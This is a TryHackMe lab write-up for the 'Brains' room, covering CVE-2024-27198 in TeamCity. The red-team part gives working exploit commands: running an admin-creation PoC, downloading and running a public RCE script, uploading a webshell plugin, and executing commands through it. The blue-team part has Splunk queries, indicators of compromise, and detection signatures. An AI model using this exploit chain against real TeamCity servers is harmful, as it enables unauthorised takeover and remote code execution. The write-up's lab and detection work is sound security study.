---
tags:
  - CTF
  - TryHackMe
  - writeup
  - red-team
  - blue-team
  - cve-2024-27198
  - teamcity
  - authentication-bypass
  - rce
  - plugin-upload
  - splunk
  - dfir
  - persistence
  - malicious-package
  - mitre-t1190
  - mitre-t1059
  - mitre-t1136
  - mitre-t1543
difficulty: Medium
platform: TryHackMe
date: 2026-05-12
status: Pwned ✅
flags:
  user: THM{faa9bac345709b6620a6200b484c7594}
---

# Brains — TryHackMe

## Summary

A two-part red/blue room centered on CVE-2024-27198, a critical (CVSS 9.8) authentication bypass vulnerability in JetBrains TeamCity versions prior to 2023.11.4. The red team phase exploited the vulnerability to create an admin account, upload a malicious webshell plugin, and retrieve a flag from the server. The blue team phase analyzed pre-staged attack artifacts in Splunk, identifying a backdoor user (`eviluser`), malicious package (`datacollector`), and uploaded plugin (`AyzzbuXY.zip`) from TeamCity activity logs, dpkg logs, and auth logs.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{faa9bac345709b6620a6200b484c7594}` |

---

## Blue Team Answers

| Question | Answer |
|---|---|
| Backdoor user created post-exploitation | `eviluser` |
| Malicious package installed | `datacollector` |
| Plugin installed after exploitation | `AyzzbuXY.zip` |

---

## Enumeration

**Target:** `10.144.136.177`

```bash
nmap -sC -sV -p- -Pn --min-rate 5000 10.144.136.177
```

```
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.2p1 Ubuntu
80/tcp    open  http     Apache httpd 2.4.41
35839/tcp open  java-rmi Java RMI
50000/tcp open  http     Apache Tomcat (TeamCity)
```

Key finding: **TeamCity on port 50000** — confirmed by the room hint "The city forgot to close its gate." The `java-rmi` port 35839 is TeamCity's internal build agent communication port.

Verified TeamCity was up and responding:
```bash
curl -s -o /dev/null -w "%{http_code}\n" http://10.144.136.177:50000/app/rest/server
# 401 — authentication required, server is live
```

---

## Red Team — CVE-2024-27198

### Vulnerability Overview

CVE-2024-27198 is an authentication bypass in JetBrains TeamCity's web component (CWE-288). An unauthenticated attacker can access the REST API by exploiting a path traversal-like technique in the JSP handling mechanism. This allows creation of administrator tokens and accounts without credentials.

- **Affected versions:** TeamCity < 2023.11.4
- **CVSS:** 9.8 Critical
- **Impact:** Unauthenticated admin access → RCE via plugin upload

### Step 1 — Admin Account Creation

```bash
# Download the PoC
searchsploit -m 51884  # CVE-2023-42793 admin account creator

# Run against target
python3 51884.py -u http://10.144.136.177:50000
```

Output:
```
[SUCCESS] Admin user created!
Username: ibrahimsql
Password: ibrahimsql
Login URL: http://10.144.136.177:50000/login.html
```

The exploit leverages the auth bypass to POST to `/app/rest/users` without authentication, creating a SYSTEM_ADMIN account.

> [!note]
> **The debug RCE endpoint was removed in newer TeamCity versions.** Older versions had `/app/rest/debug/processes` which allowed direct OS command execution. TeamCity 2023.11.3 no longer ships this endpoint — plugin upload is the only RCE path on modern vulnerable versions.

### Step 2 — RCE via Malicious Plugin Upload

The W01fh4cker PoC handles the full exploit chain — admin creation + plugin upload + webshell activation:

```bash
# Download full RCE PoC
wget https://raw.githubusercontent.com/W01fh4cker/CVE-2024-27198-RCE/main/CVE-2024-27198-RCE.py -O teamcity_rce.py

# Install dependencies
pip install requests urllib3 faker --break-system-packages

# Execute
python3 teamcity_rce.py -t http://10.144.136.177:50000
```

Output:
```
[+] User added successfully, username: w5j48vr8, password: GJpyPqzDEn, user ID: 12
[+] The target operating system version is linux
[!] The current version is: 2023.11.3 (build 147512)
[!] The program will automatically upload the webshell ofbehinder3.0
[+] The malicious plugin sw4run9g was successfully uploaded and is trying to be activated
[+] Successfully load plugin sw4run9g
[+] The malicious plugin sw4run9g was successfully activated!
    Webshell url: http://10.144.136.177:50000/plugins/sw4run9g/sw4run9g.jsp
[+] Please start executing commands freely! Type <quit> to end command execution
command >
```

The plugin upload works because TeamCity allows admin users to install external plugins via the REST API. The PoC uploads a Behinder3.0 webshell packaged as a `.zip` plugin file, which TeamCity loads and serves as a JSP page.

> [!important]
> **The plugin path for JSP execution is `/plugins/<plugin_name>/<plugin_name>.jsp`.** The plugin zip must contain a JSP file at the root level named identically to the plugin. A JSP in a `server/` subdirectory will NOT be served — the file must be at the zip root.

### Step 3 — Flag Retrieval

```bash
command > id
# ubuntu

command > cat /home/ubuntu/flag.txt
# THM{faa9bac345709b6620a6200b484c7594}
```

**Flag: `THM{faa9bac345709b6620a6200b484c7594}`**

---

## Attack Chain Summary

```
CVE-2024-27198 Auth Bypass
  │
  ├── POST /app/rest/users (unauthenticated)
  │   → Admin account created (ibrahimsql:ibrahimsql)
  │
  ├── POST /app/rest/users/id:1/tokens/<name>
  │   → Admin bearer token obtained
  │
  ├── POST /uploadPlugin.html (with admin token)
  │   → Behinder3.0 webshell uploaded as sw4run9g.zip plugin
  │   → Plugin activated by TeamCity
  │
  ├── GET /plugins/sw4run9g/sw4run9g.jsp
  │   → Webshell accessible, OS commands execute as ubuntu
  │
  └── cat /home/ubuntu/flag.txt
      → THM{faa9bac345709b6620a6200b484c7594}
```

---

## Blue Team — Splunk Analysis

### Setup

- **Splunk URL:** `http://10.144.136.177:8000` (same machine, different port)
- **Credentials:** `splunk:analyst123`
- **Important:** Set time range to **All Time** — the attack logs are from 2024, outside the default 24h window

### Data Inventory

```
index=* earliest=0
| stats count by sourcetype source
```

| Sourcetype | Source | Events |
|---|---|---|
| `auth_logs` | `/var/log/auth.log` | Auth events |
| `packages` | `/var/log/dpkg.log` | Package install/remove |
| `teamcity_activities` | `/opt/teamcity/TeamCity/logs/teamcity-activities.log` | TeamCity audit |

Total: **4,378 events** across 3 sourcetypes.

### Q1 — Backdoor User

```
index=* sourcetype=auth_logs (useradd OR adduser OR "new user" OR "account added") earliest=0
| table _time, host, message
| sort _time
```

Key event:
```
Jul  4 22:32:37 brains useradd[11207]: new user: name=eviluser, UID=1001, GID=1001, 
home=/home/eviluser, shell=/bin/bash, from=/dev/pts/0
```

**Answer: `eviluser`**

Note: `fwupd-refresh` was also created (Aug 2, 2024) as a stealthier persistence account mimicking a legitimate firmware update service. The room wanted `eviluser` — the obviously malicious named account created July 4 during the initial attack.

> [!warning]
> **Attackers create both obvious and stealthy persistence accounts.** `eviluser` is the visible backdoor; `fwupd-refresh` (shell=/usr/sbin/nologin, home=/run/systemd) mimics a legitimate system service. In real IR, both would be investigated — the stealth account is the more dangerous one for long-term persistence.

### Q2 — Malicious Package

```
index=* sourcetype=packages "status installed" earliest="07/01/2024:00:00:00" latest="07/10/2024:23:59:59"
| table _time, host, message
| sort _time
```

Key event:
```
2024-07-04 22:58:25 install datacollector:amd64 <none> 1.0
2024-07-04 22:58:25 status installed datacollector:amd64 1.0
```

**Answer: `datacollector`**

Installed 26 minutes after the TeamCity exploit. Version 1.0, custom package — not from any legitimate repository.

> [!note]
> **Malicious packages often use innocuous-sounding names.** `datacollector` sounds like a legitimate monitoring tool. Combined with the timing (during active exploitation) and version 1.0 (no legitimate package history), it's clearly attacker-installed. Always correlate package installation timestamps against known attack activity windows.

### Q3 — Malicious Plugin

```
index=* sourcetype=teamcity_activities earliest="07/04/2024:21:00:00" latest="07/04/2024:23:59:59"
| table _time, host, message
| sort _time
```

Key events (full attack timeline from TeamCity logs):
```
22:08:09  New user created: user with id=11
22:08:09  user_create: "user with id=11" created by "user with id=11"  ← self-created via auth bypass
22:08:31  plugin_uploaded: Plugin "AyzzbuXY" updated by "user with id=11"
          → /home/ubuntu/.BuildServer/plugins/AyzzbuXY.zip
22:16:12  New user created: user with id=12  ← second admin account
22:16:12  user_create: "user with id=12" created by "user with id=12"
```

**Answer: `AyzzbuXY.zip`**

> [!important]
> **The plugin answer required the `.zip` extension.** `AyzzbuXY` alone was not accepted — the full filename `AyzzbuXY.zip` as logged in the TeamCity audit trail was required.

> [!note]
> **"User created by themselves" is a definitive CVE-2024-27198 indicator.** Legitimate user creation shows an admin creating a new user. The auth bypass creates a user via an unauthenticated request — the new user ID appears as both creator and created (`user with id=11` created by `user with id=11`). This self-referential creation is a reliable Splunk detection signature for this CVE.

---

## Reconstructed Attack Timeline

```
2024-07-04 21:39:35  TeamCity server started
2024-07-04 22:08:09  CVE-2024-27198 exploited — admin user id=11 self-created
2024-07-04 22:08:31  Malicious plugin AyzzbuXY.zip uploaded by user id=11
2024-07-04 22:16:12  Second admin account user id=12 created
2024-07-04 22:32:37  eviluser created via shell access (uid=1001, /bin/bash)
2024-07-04 22:58:25  datacollector package installed (v1.0)
2024-08-02 08:41:04  fwupd-refresh stealth account created (uid=113, /sbin/nologin)
```

---

## Detection Engineering

### Splunk — CVE-2024-27198 Detection Signatures

```
# Self-created TeamCity admin (definitive auth bypass indicator)
index=* sourcetype=teamcity_activities "user_create" earliest=0
| rex field=message "\"(?<new_user>user with id=\d+)\" was created by \"(?<creator>user with id=\d+)\""
| where new_user=creator
| table _time, host, message

# Plugin upload by non-standard user
index=* sourcetype=teamcity_activities "plugin_uploaded" earliest=0
| table _time, host, message

# Suspicious package installation (version 1.0, unknown packages)
index=* sourcetype=packages "status installed" earliest=0
| rex field=message "status installed (?<package>\S+) (?<version>\S+)"
| where version="1.0"
| table _time, host, package, version
```

### Indicators of Compromise

| Indicator | Type | Notes |
|---|---|---|
| `eviluser` | Username | Backdoor account, uid=1001, /bin/bash |
| `fwupd-refresh` | Username | Stealth persistence, uid=113, /sbin/nologin |
| `datacollector` v1.0 | Package | Malicious package installed post-exploitation |
| `AyzzbuXY.zip` | Plugin | Behinder3.0 webshell plugin (random name per run) |
| User self-creation in TeamCity | Behavioral | Definitive CVE-2024-27198 indicator |
| `/home/ubuntu/.BuildServer/plugins/` | Path | TeamCity plugin install directory |

---

## Key Concepts

**CVE-2024-27198 authentication bypass mechanism**
The vulnerability exploits a flaw in TeamCity's JSP handling where specially crafted URLs bypass authentication middleware. The attacker sends unauthenticated requests to `/app/rest/users` to create admin accounts, then uses those accounts to generate bearer tokens. The path traversal-like bypass allows the request to reach the REST API handler without going through the normal authentication chain.

**TeamCity plugin upload as RCE vector**
TeamCity supports external plugin installation by admin users. Plugins are ZIP files containing JSP pages, Java classes, and a `teamcity-plugin.xml` descriptor. When an admin uploads a plugin, TeamCity extracts it to `.BuildServer/plugins/` and serves JSP files directly via Tomcat. A JSP containing Java Runtime execution code provides arbitrary OS command execution in the context of the TeamCity service account.

**Self-referential user creation as a detection primitive**
When CVE-2024-27198 is exploited, the REST API creates a user without an authenticated session. TeamCity logs the creator as the new user ID itself — producing the signature `"user with id=N" was created by "user with id=N"`. Legitimate admin-created users always show a different creator ID. This is a zero-false-positive detection for this specific CVE.

**Stealth vs. obvious persistence accounts**
`eviluser` (obvious) vs. `fwupd-refresh` (stealth) represent two persistence strategies. Obvious accounts are quick to create and don't require knowledge of the target environment. Stealth accounts mimic legitimate service accounts — correct naming convention, nologin shell, system-range UID, home directory in `/run/` or `/var/`. Both serve as persistence but the stealth account is harder to identify during triage without baselining legitimate accounts.

---

## Calibration Notes

**Splunk time range must be set to All Time.** Default search window is 24 hours — the staged attack happened in July–August 2024. All queries returned 0 results until switching to `earliest=0`.

**Plugin answer required `.zip` extension.** `AyzzbuXY` was incorrect; `AyzzbuXY.zip` was correct. Always check the exact format logged in the audit trail, not just the plugin name.

**Backdoor user was `eviluser` not `fwupd-refresh`.** Both were created post-exploitation but `eviluser` (July 4) was the initial backdoor while `fwupd-refresh` (August 2) was a stealthier follow-up persistence account.

**Metasploit TeamCity modules failed with `uninitialized constant HTTP` error** — a Ruby gem dependency issue in the local MSF installation. Bypassed using standalone Python PoCs (`51884.py` for account creation, `teamcity_rce.py` for full RCE).

---

## Lessons Learned

1. **"The city forgot to close its gate" = TeamCity.** Wordplay-based room hints map directly to service names. TeamCity on a non-standard port (50000) with a known critical CVE is the intended attack path.

2. **Always set Splunk time range to All Time when analyzing historical incidents.** Default 24h/7d windows miss historical attack data. Pre-staged lab attacks typically happened weeks or months before the exercise.

3. **CVE-2024-27198 leaves a unique fingerprint: self-referential user creation.** `"user with id=N" was created by "user with id=N"` in TeamCity activity logs is a definitive indicator requiring no additional context.

4. **TeamCity plugin RCE requires JSP at ZIP root, not in subdirectories.** A JSP in `server/monitoring.jsp` inside the plugin ZIP will not be served. The JSP must be at the root of the ZIP and named identically to the plugin.

5. **Correlate timestamps across log sources for attack timeline reconstruction.** Aligning TeamCity activity logs, auth logs, and dpkg logs by timestamp revealed the complete attack sequence: exploit → plugin → second account → shell account → package install → stealth account.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning / service enumeration |
| `51884.py` (CVE-2023-42793) | TeamCity admin account creation |
| `teamcity_rce.py` (W01fh4cker) | Full CVE-2024-27198 RCE via plugin upload |
| Splunk | Log analysis — auth, dpkg, TeamCity activity |
| `curl` | Service verification, manual API testing |

---

*TryHackMe — Brains | Pwned ✅*
